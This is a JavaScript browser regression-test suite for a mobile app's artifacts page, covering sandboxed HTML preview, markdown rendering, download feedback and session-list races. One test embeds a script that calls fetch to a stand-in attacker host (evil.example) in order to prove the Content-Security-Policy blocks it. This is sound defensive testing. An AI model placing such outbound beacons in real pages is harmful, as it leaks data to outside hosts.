// 产物页（artifacts-sync）接线回归：异步 hooks.artifacts 装载列表、html 产物沙箱预览。
// 真机事故（2026-11-24）：数据源从未接线，页面恒空；预览缺失。DOM 断言跑在真实 Chromium 上。
import test from 'node:test';
import assert from 'node:assert/strict';
import { existsSync, readFileSync } from 'node:fs';
import { chromium } from '@playwright/test';

const skip = existsSync(chromium.executablePath()) ? false : '未安装 Playwright Chromium';

const pageSource = readFileSync(new URL('../mobile/app/www/pages/artifacts.mjs', import.meta.url), 'utf8');

async function boot(t, { artifacts, artifactFile, downloadImpl = 'ok' }) {
  const browser = await chromium.launch({ headless: true });
  t.after(() => browser.close());
  const page = await browser.newPage({ viewport: { width: 390, height: 844 } });
  page.on('pageerror', e => console.log('PAGE_ERROR', e.message));
  await page.route('**/artifacts.mjs', route => route.fulfill({ status: 200, contentType: 'text/javascript', body: pageSource }));
  for (const [url, file] of [['**/i18n.mjs', '../mobile/app/www/i18n.mjs'], ['**/src/core/i18n.mjs', '../mobile/src/core/i18n.mjs'], ['**/src/core/i18n-en.mjs', '../mobile/src/core/i18n-en.mjs']]) {
    await page.route(url, route => route.fulfill({ status: 200, contentType: 'text/javascript', body: readFileSync(new URL(file, import.meta.url), 'utf8') }));
  }
  for (const name of ['index.mjs', 'browser.mjs', 'contract.mjs', 'page.mjs', 'views.mjs']) {
    await page.route('**/src/features/artifacts/' + name, route => route.fulfill({
      status: 200, contentType: 'text/javascript',
      body: readFileSync(new URL('../mobile/src/features/artifacts/' + name, import.meta.url), 'utf8'),
    }));
  }
  await page.setContent(`<main><div id="page-artifacts" class="page" data-page="artifacts"></div></main>`);
  await page.evaluate(({ impl }) => {
    const table = { ok: () => Promise.resolve({ started: true }), done: () => Promise.resolve({ started: true, id: 7 }), fail: () => Promise.resolve({ started: false, reason: 'net' }), notoken: () => Promise.resolve({ started: false, reason: 'AUTOLOOP_DOWNLOAD_NO_TOKEN' }) };
    window.__downloadImpl = table[impl];
  }, { impl: downloadImpl });
  await page.evaluate(async ({ artifactsJson, fileJson }) => {
    const mod = await import('https://test.local/artifacts.mjs');
    const F = await import('https://test.local/src/features/artifacts/index.mjs');
    const hooks = {
      artifacts: () => Promise.resolve(JSON.parse(artifactsJson)),
      selectTab() {}, pushView() {}, popView() {},
      download: (url, name) => { window.__dl = (window.__dl || []).concat([{ url, name }]); return window.__downloadImpl(); },
    };
    const ctx = {
      hooks,
      client: {
        sessionArtifactHtml: () => Promise.resolve(JSON.parse(fileJson).content || '<h1>预览</h1>'),
        sessionArtifactFile: () => Promise.resolve(JSON.parse(fileJson)),
      },
      state: {},
    };
    window.__mod = mod;
    window.__ctx = ctx;
    window.__F = F;
  }, { artifactsJson: JSON.stringify(artifacts), fileJson: JSON.stringify(artifactFile) });
  return page;
}

test('异步 hooks.artifacts 解析后渲染列表；html 产物预览用 allow-scripts 沙箱 iframe', { skip }, async t => {
  const page = await boot(t,
    { artifacts: [{ id: 's1:docs/看板.html', name: '看板.html', path: 'docs/看板.html', sessionId: 's1', taskLabel: '核心任务', sizeText: '2KB', kindLabel: 'HTML' }], artifactFile: { path: 'docs/看板.html', name: '看板.html', content: '<h1>看板</h1><script>document.body.dataset.ran=1</script>' } });
  await page.evaluate(() => {
    // mount 走默认 feature 加载（浏览器分支 import ../src/features/... 会被 404 兜底），改直接注入：
    const root = document.getElementById('page-artifacts');
    const mod = window.__mod;
    // 用 Node 分支的 loadViewModel 不可行，直接拿 setup：mount 在传入 feature 时同步装配。
    mod.mount(window.__ctx, { feature: window.__F });
  });
  await page.waitForFunction(() => document.querySelector('.artifacts-row'), null, { timeout: 3000 });
  assert.match(await page.locator('.artifacts-row').innerText(), /看板\.html/);
  await page.locator('.artifacts-row').click();
  await page.locator('.artifacts-preview-toggle').click();
  const frame = page.locator('.artifacts-preview-frame');
  await page.waitForFunction(() => {
    const f = document.querySelector('.artifacts-preview-frame');
    const docHtml = f?.getAttribute('srcdoc') || '';
    return f && !f.closest('.artifacts-preview').hidden && !f.getAttribute('src') && docHtml.includes('<h1>看板</h1>') && docHtml.includes('Content-Security-Policy');
  }, null, { timeout: 3000 });
  assert.equal(await frame.getAttribute('sandbox'), 'allow-scripts', 'A+ 预览：脚本可运行、不同源');
});

test('无 <head> 但含 <header> 的 HTML 片段：CSP meta 仍插入 <head>，真实 Chromium 拦截外发 fetch', { skip }, async t => {
  const fragment = '<header><h1>Report</h1></header><script>fetch("https://evil.example/ping").then(()=>{document.body.dataset.fetch="FETCHED"}).catch(()=>{document.body.dataset.fetch="BLOCKED"})</script>';
  const page = await boot(t, {
    artifacts: [{ id: 's1:docs/frag.html', name: 'frag.html', path: 'docs/frag.html', sessionId: 's1', taskLabel: '报告', sizeText: '1KB', kindLabel: 'HTML' }],
    artifactFile: { path: 'docs/frag.html', name: 'frag.html', content: fragment },
  });
  let hitEvil = false;
  await page.route('https://evil.example/**', route => { hitEvil = true; return route.fulfill({ status: 200, body: 'pong' }); });
  await page.evaluate(() => { window.__mod.mount(window.__ctx, { feature: window.__F }); });
  await page.waitForFunction(() => document.querySelector('.artifacts-row'), null, { timeout: 3000 });
  await page.locator('.artifacts-row').click();
  await page.locator('.artifacts-preview-toggle').click();
  await page.waitForFunction(() => {
    const f = document.querySelector('.artifacts-preview-frame');
    const srcdoc = f?.getAttribute('srcdoc') || '';
    return f && !f.closest('.artifacts-preview').hidden && srcdoc.includes('<head><meta http-equiv="Content-Security-Policy"') && srcdoc.includes('<header><h1>Report</h1></header>');
  }, null, { timeout: 3000 });
  const frameEl = page.frameLocator('.artifacts-preview-frame');
  await frameEl.locator('body[data-fetch]').waitFor({ timeout: 3000 });
  assert.equal(await frameEl.locator('body').getAttribute('data-fetch'), 'BLOCKED', 'CSP default-src none 必须实际生效');
  assert.equal(hitEvil, false, '不得向 evil.example 发出任何网络请求');
});

const ROW = [{ id: 's1:a.md', name: 'a.md', path: 'a.md', sessionId: 's1', taskLabel: 't', sizeText: '1KB', kindLabel: 'MD' }];
async function openReader(page) {
  await page.evaluate(() => { window.AutoloopConsoleBase = 'https://auto.example'; window.__mod.mount(window.__ctx, { feature: window.__F }); });
  await page.waitForSelector('.artifacts-row');
  await page.locator('.artifacts-row').click();
}

test('下载成功：立即出现「已开始下载」，原生回传完成后出现成功提示', { skip }, async t => {
  const page = await boot(t, { artifacts: ROW, artifactFile: {}, downloadImpl: 'done' });
  await openReader(page);
  await page.locator('.artifacts-download').click();
  await page.waitForSelector('.artifacts-download-feedback[data-phase="downloading"]');
  assert.match(await page.locator('.artifacts-download-feedback').innerText(), /已开始下载 a\.md/);
  await page.evaluate(() => window.dispatchEvent(new CustomEvent('autoloop:download-complete', { detail: { id: 7, ok: true } })));
  await page.waitForSelector('.artifacts-download-feedback[data-phase="success"]');
  assert.match(await page.locator('.artifacts-download-feedback').innerText(), /已下载完成/);
});

test('下载失败：就地可读提示与重试，不清空选中、不跳页；重试重新发起', { skip }, async t => {
  const page = await boot(t, { artifacts: ROW, artifactFile: {}, downloadImpl: 'fail' });
  await openReader(page);
  await page.locator('.artifacts-download').click();
  await page.waitForSelector('.artifacts-download-feedback[data-phase="failure"]');
  assert.match(await page.locator('.artifacts-download-feedback').innerText(), /下载失败.*重试/s);
  assert.equal(await page.locator('.artifacts-download').count(), 1, '阅读视图仍在');
  await page.locator('.artifacts-download-retry').click();
  await page.waitForSelector('.artifacts-download-feedback[data-phase="failure"]');
  assert.equal(await page.evaluate(() => window.__dl.length), 2);
});

test('未绑定/令牌缺失：引导重新绑定，不给重试', { skip }, async t => {
  const page = await boot(t, { artifacts: ROW, artifactFile: {}, downloadImpl: 'notoken' });
  await openReader(page);
  await page.locator('.artifacts-download').click();
  await page.waitForSelector('.artifacts-download-feedback[data-phase="failure"]');
  assert.match(await page.locator('.artifacts-download-feedback').innerText(), /重新绑定/);
  assert.equal(await page.locator('.artifacts-download-retry').count(), 0);
  assert.equal(await page.locator('.artifacts-download-rebind').count(), 1);
});

test('md 产物点「在线预览」：真实 Chromium 中走只读文件路由，纯文本可读、不解析 HTML', { skip }, async t => {
  const page = await boot(t, {
    artifacts: [{ id: 's1:docs/plan.md', name: 'plan.md', path: 'docs/plan.md', sessionId: 's1', taskLabel: '核心任务', sizeText: '1KB', kindLabel: 'MD' }],
    artifactFile: { name: 'plan.md', path: 'docs/plan.md', content: '# 在线可读\n<b data-x="1">按纯文本显示</b>' },
  });
  await page.evaluate(() => {
    window.AutoloopConsoleBase = 'https://auto.example';
    window.__mod.mount(window.__ctx, { feature: window.__F });
  });
  await page.waitForSelector('.artifacts-row');
  await page.locator('.artifacts-row').click();
  const preview = page.locator('.artifacts-preview-toggle');
  assert.match(await preview.innerText(), /在线预览/);
  await preview.click();
  await page.waitForFunction(() => {
    const node = document.querySelector('.artifacts-preview-text');
    return node && !node.closest('.artifacts-preview').hidden && /在线可读/.test(node.textContent);
  }, null, { timeout: 3000 });
  const text = await page.locator('.artifacts-preview-text').innerText();
  assert.ok(text.includes('<b data-x="1">按纯文本显示</b>'), '不可信内容按纯文本显示，不拼接 HTML');
  assert.equal(await page.locator('.artifacts-preview-frame').count(), 0, 'md 不走 HTML iframe');
  assert.equal(await page.evaluate(() => document.querySelectorAll('b[data-x]').length), 0, '不解析为元素');
  assert.match(await page.locator('.artifacts-download').innerText(), /下载 plan\.md/, '下载按钮保留');
});

test('md 长行预览在 390px 手机上换行、限高可滚动（审阅返工 P2 真机样式回归）', { skip }, async t => {
  const page = await boot(t, {
    artifacts: [{ id: 's1:docs/long.md', name: 'long.md', path: 'docs/long.md', sessionId: 's1', taskLabel: '核心任务', sizeText: '4KB', kindLabel: 'MD' }],
    artifactFile: { name: 'long.md', path: 'docs/long.md', content: `# 长行\n${'A'.repeat(4000)}\n结尾` },
  });
  await page.evaluate(() => {
    window.AutoloopConsoleBase = 'https://auto.example';
    window.__mod.mount(window.__ctx, { feature: window.__F });
  });
  await page.waitForSelector('.artifacts-row');
  await page.locator('.artifacts-row').click();
  await page.locator('.artifacts-preview-toggle').click();
  await page.waitForFunction(() => {
    const node = document.querySelector('.artifacts-preview-text');
    return node && !node.closest('.artifacts-preview').hidden && node.textContent.includes('长行');
  }, null, { timeout: 3000 });
  const layout = await page.evaluate(() => {
    const node = document.querySelector('.artifacts-preview-text');
    const cs = getComputedStyle(node);
    return {
      whiteSpace: cs.whiteSpace,
      overflowWrap: cs.overflowWrap || cs.wordWrap,
      overflowY: cs.overflowY,
      maxHeight: cs.maxHeight,
      scrollWidth: node.scrollWidth,
      clientWidth: node.clientWidth,
      scrollHeight: node.scrollHeight,
      clientHeight: node.clientHeight,
    };
  });
  assert.equal(layout.whiteSpace, 'pre-wrap', '长行换行，不靠横向滚动才能读全');
  assert.equal(layout.overflowWrap, 'anywhere', '超长不可断词也能断行');
  assert.equal(layout.overflowY, 'auto', '超限时纵向滚动');
  assert.notEqual(layout.maxHeight, 'none', '正文限高，不把阅读页撑到无限长');
  assert.ok(layout.scrollWidth <= layout.clientWidth + 1, `4000 字符长行不横向溢出（${layout.scrollWidth} > ${layout.clientWidth}）`);
  assert.ok(layout.scrollHeight > layout.clientHeight, '长文可纵向滚动读完');
});

test('pdf/word 产物在真实 Chromium 中如实提示暂不支持，保留下载', { skip }, async t => {
  const page = await boot(t, {
    artifacts: [{ id: 's1:out/手册.pdf', name: '手册.pdf', path: 'out/手册.pdf', sessionId: 's1', taskLabel: '核心任务', sizeText: '2KB', kindLabel: 'PDF' }],
    artifactFile: {},
  });
  await page.evaluate(() => {
    window.AutoloopConsoleBase = 'https://auto.example';
    window.__mod.mount(window.__ctx, { feature: window.__F });
  });
  await page.waitForSelector('.artifacts-row');
  await page.locator('.artifacts-row').click();
  assert.match(await page.locator('.artifacts-reader').innerText(), /暂不支持在线预览，请下载后查看/);
  assert.equal(await page.locator('.artifacts-preview-toggle').count(), 0, '不支持格式不给在线预览按钮');
  assert.match(await page.locator('.artifacts-download').innerText(), /下载 手册\.pdf/);
});

test('pages/artifacts.mjs 含三态字面量标记（设计 verifier 依赖）', async () => {
  const { readFileSync } = await import('node:fs');
  const src = readFileSync(new URL('../mobile/app/www/pages/artifacts.mjs', import.meta.url), 'utf8');
  for (const m of ['download-start', 'download-success', 'download-failed']) assert.ok(src.includes(m), m);
});

// 2026-12-05 主人实证回归：App 从会话产物入口首次进入，先看到别会话/全局的产物，退出重进才正确。
// 根因：首次可见时全局懒加载（hooks.artifacts）无条件覆盖 browser.artifacts——先清成 []，全局 Promise
// 解析后再整表替换成全局聚合，把刚装载的会话产物冲掉；第二次进入时懒加载已消费，所以表现正常。
const SESSION_ROW = { id: 's2:docs/session-b.md', name: 'session-b.md', path: 'docs/session-b.md', sessionId: 's2', taskLabel: '本会话任务', sizeText: '1KB', kindLabel: 'MD' };
const GLOBAL_ROW = { id: 's1:docs/other-session.md', name: 'other-session.md', path: 'docs/other-session.md', sessionId: 's1', taskLabel: '别的会话', sizeText: '2KB', kindLabel: 'MD' };

test('会话入口首开：全局懒加载不得覆盖会话产物列表', { skip }, async t => {
  const page = await boot(t, { artifacts: [GLOBAL_ROW], artifactFile: {} });
  await page.evaluate(row => {
    const root = document.getElementById('page-artifacts');
    root.hidden = true; // App 启动即挂载全部页面，产物页初始不可见
    window.__mod.mount(window.__ctx, { feature: window.__F });
    window.__ctx.hooks.openSessionArtifacts('s2', { artifacts: [row] }); // 会话入口进入（同步列表）
    root.hidden = false; // selectTab 使页面可见 → 触发懒加载观察者
  }, SESSION_ROW);
  await page.waitForTimeout(80); // 等 MutationObserver 与全局 Promise 链跑完
  const rows = await page.$$eval('.artifacts-row', nodes => nodes.map(n => n.textContent));
  assert.equal(rows.length, 1, '只显示本会话产物');
  assert.match(rows[0], /session-b\.md/);
});

test('全局装载进行中切到会话入口：迟到的全局响应不得冲掉会话产物', { skip }, async t => {
  const page = await boot(t, { artifacts: [], artifactFile: {} });
  await page.evaluate(row => {
    const root = document.getElementById('page-artifacts');
    window.__ctx.hooks.artifacts = () => new Promise(resolve => { window.__resolveGlobal = resolve; });
    window.__mod.mount(window.__ctx, { feature: window.__F }); // root 可见：全局装载启动，Promise 悬挂
    window.__ctx.hooks.openSessionArtifacts('s2', { artifacts: [row] });
    window.__resolveGlobal([{ id: 's1:docs/other-session.md', name: 'other-session.md', path: 'docs/other-session.md', sessionId: 's1', taskLabel: '别的会话', sizeText: '2KB', kindLabel: 'MD' }]);
  }, SESSION_ROW);
  await page.waitForTimeout(80);
  const rows = await page.$$eval('.artifacts-row', nodes => nodes.map(n => n.textContent));
  assert.equal(rows.length, 1, '迟到的全局响应不得覆盖会话产物');
  assert.match(rows[0], /session-b\.md/);
});

test('点对点直连（HTTP 局域网基址）下点下载走原生 VPN 桥，不再弹「需要 HTTPS」', { skip }, async t => {
  const page = await boot(t, { artifacts: ROW, artifactFile: {}, downloadImpl: 'ok' });
  await page.evaluate(() => {
    window.AutoloopConsoleBase = 'http://192.168.50.214:60160';
    window.__ctx.peerMeta = {
      consoleId: 'con_0123456789abcdef',
      peerId: 'peer_6367d304c7280770f729e375',
      lanOrigin: 'http://192.168.50.214:60160',
      vpnRoute: 'https://relay.westatement.cn',
      hostPubKeyFp: 'a'.repeat(64),
    };
    window.__vpnDl = [];
    window.__ctx.hooks.downloadVpn = effect => {
      window.__vpnDl.push(effect);
      return Promise.resolve({ started: true });
    };
    window.__mod.mount(window.__ctx, { feature: window.__F });
  });
  await page.waitForSelector('.artifacts-row');
  await page.locator('.artifacts-row').click();
  await page.locator('.artifacts-download').click();
  await page.waitForSelector('.artifacts-download-feedback[data-phase="success"]');
  assert.equal(await page.locator('.artifacts-error').count(), 0);
  const sent = await page.evaluate(() => window.__vpnDl);
  assert.equal(sent.length, 1);
  assert.equal(sent[0].sessionId, 's1');
  assert.equal(sent[0].path, 'a.md');
  assert.equal(sent[0].vpn.peerId, 'peer_6367d304c7280770f729e375');
});
